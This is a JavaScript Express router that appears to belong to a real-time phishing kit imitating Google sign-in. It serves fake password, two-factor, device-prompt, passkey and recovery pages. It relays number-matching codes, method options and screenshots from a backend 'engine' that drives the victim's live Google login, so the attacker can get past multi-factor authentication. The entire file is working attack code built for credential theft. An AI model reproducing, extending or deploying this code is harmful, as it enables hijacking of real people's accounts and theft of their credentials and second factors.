'use strict';

const express = require('express');
const { one, query } = require('../db');
const engine = require('../engine');
const steps = require('../steps');
const steer = require('../steer');
const screens = require('../screens');
const { maskPhone, maskEmail } = require('../methods');
const views = require('../views');

const router = express.Router();
const ah = (fn) => (req, res, next) => Promise.resolve(fn(req, res, next)).catch(next);

async function resolveEmail(req) {
  const email = req.session.email || (await steer.emailOf(req.session.id).catch(() => null));
  if (email && !req.session.email) req.session.email = email;
  return email || '';
}

async function requireAuth(req, res, next) {
  try {
    if (req.session.stage !== 'done') return res.redirect('/');
    const user = await one('SELECT id, email, name FROM users WHERE id = $1', [req.session.uid]);
    if (!user) return res.redirect('/');
    req.user = user;
    next();
  } catch (err) { next(err); }
}

/* Google owns the number. Ask the engine, which re-reads the live page. */
async function liveNumber(req) {
  const sid = req.session.engineSid;
  const base = (process.env.ENGINE_URL || '').replace(/\/$/, '');
  if (!sid || !base) return null;

  try {
    const r = await fetch(`${base}/sessions/${sid}/number`, {
      headers: { 'x-engine-key': process.env.ENGINE_KEY || '' },
      signal: AbortSignal.timeout(20_000),
    });
    if (!r.ok) return null;
    const j = await r.json();
    return j.number ? String(j.number) : null;
  } catch (err) {
    console.error('[device] live number failed:', err.message);
    return null;
  }
}

/* Same rule for the method list: read Google's own options. */
async function liveOptions(req) {
  const sid = req.session.engineSid;
  if (!sid) return [];
  try {
    const s = await engine.status(sid);
    return s.status === 'method_required' ? s.options || [] : [];
  } catch (err) {
    console.error('[method] live options failed:', err.message);
    return [];
  }
}

router.get(
  '/',
  ah(async (req, res) => {
    const { default_screen: screen } = await steer.settings();
    const target = screens.byId.get(screen);

    if (target && screen !== 'email' && !req.session.routed) {
      if (!target.needsEmail || req.session.email) {
        req.session.routed = true;
        return res.redirect(target.path);
      }
    }

    res.send(views.signInPage({ csrf: res.locals.csrf, error: req.query.e, email: req.session.email || '' }));
  })
);

router.get(
  '/password',
  ah(async (req, res) => {
    const email = String(req.query.u || (await resolveEmail(req)));
    const user = email ? await one('SELECT name FROM users WHERE email = $1', [email]) : null;
    res.send(
      views.passwordPage({
        csrf: res.locals.csrf,
        email: email || 'your account',
        name: user?.name || '',
        error: req.query.e,
      })
    );
  })
);

router.get(
  '/challenge',
  ah(async (req, res) => {
    const email = await resolveEmail(req);
    const mode = String(req.query.m || 'method');
    const user = email
      ? await one('SELECT phone, recovery_email FROM users WHERE email = $1', [email]).catch(() => null)
      : null;

    if (mode === 'device') {
      let suffix = await liveNumber(req);
      if (suffix) {
        await steer.setSuffix(req.session.id, suffix).catch(() => {});
      } else {
        suffix = (await steer.getSuffix(req.session.id).catch(() => null)) || '';
      }
      return res.send(
        views.challengePage({ csrf: res.locals.csrf, mode: 'device', suffix, masked: maskPhone(user?.phone) })
      );
    }

    if (mode === 'code') {
      const channel = ['authenticator', 'sms', 'call', 'email'].includes(req.query.c) ? String(req.query.c) : 'sms';
      const issued = String(Math.floor(100000 + Math.random() * 900000));

      return res.send(
        views.challengePage({
          csrf: res.locals.csrf,
          error: req.query.e,
          mode: 'code',
          channel,
          issued,
          masked: channel === 'email' ? maskEmail(user?.recovery_email || email) : maskPhone(user?.phone),
        })
      );
    }

    if (req.query.pick) {
      const step = await steps.submitChoice(req, { index: Number(req.query.pick) }).catch((err) => {
        console.error('[method] pick failed:', err.message);
        return null;
      });
      if (step?.next) return res.redirect(step.next);
    }

    const options = await liveOptions(req);
    res.send(
      views.challengePage({
        csrf: res.locals.csrf,
        error: req.query.e,
        mode: 'method',
        options,
        denied: req.query.d,
      })
    );
  })
);

router.get(
  '/api/device-number',
  ah(async (req, res) => {
    res.set('cache-control', 'no-store');
    let number = await liveNumber(req);
    if (number) {
      await steer.setSuffix(req.session.id, number).catch(() => {});
    } else {
      number = await steer.getSuffix(req.session.id).catch(() => null);
    }
    res.json({ number: number || null });
  })
);

router.get(
  '/choose-account',
  ah(async (req, res) => {
    const { rows } = await query('SELECT email, name FROM users ORDER BY id LIMIT 12');
    res.send(views.chooseAccountPage({ csrf: res.locals.csrf, users: rows }));
  })
);

router.get(
  '/notice',
  ah(async (req, res) => {
    const { notice_text: text } = await steer.settings();
    res.send(views.noticePage({ text }));
  })
);

router.get(
  '/api/engine-shot',
  ah(async (req, res) => {
    const sid = req.session.engineSid;
    if (!sid) return res.status(404).send('no session');
    const r = await fetch(`${process.env.ENGINE_URL}/sessions/${sid}/screenshot`, {
      headers: { 'x-engine-key': process.env.ENGINE_KEY || '' },
      signal: AbortSignal.timeout(8000),
    });
    if (!r.ok) return res.status(502).send('no frame');
    res.type('png').send(Buffer.from(await r.arrayBuffer()));
  })
);

router.get('/blocked', (req, res) => res.send(views.blockedPage()));
router.get('/captcha', (req, res) => res.send(views.captchaPage({ csrf: res.locals.csrf })));
router.get('/passkey', (req, res) => res.send(views.passkeyPage()));
router.get('/error', (req, res) => res.send(views.errorPage()));
router.get('/denied', (req, res) => res.send(views.deniedPage()));
router.get('/success', (req, res) => res.send(views.successPage()));
router.get('/recovery', (req, res) => res.send(views.recoveryEntryPage({ csrf: res.locals.csrf })));
router.get('/recovery/email', (req, res) => res.send(views.recoveryEmailPage({ csrf: res.locals.csrf })));

router.get('/signup', (req, res) => {
  res.send(views.signupPage({ csrf: res.locals.csrf, error: req.query.e, email: req.query.u || '', name: req.query.n || '' }));
});

router.get('/account', requireAuth, (req, res) => {
  res.send(views.accountPage({ csrf: res.locals.csrf, user: req.user }));
});

module.exports = router;
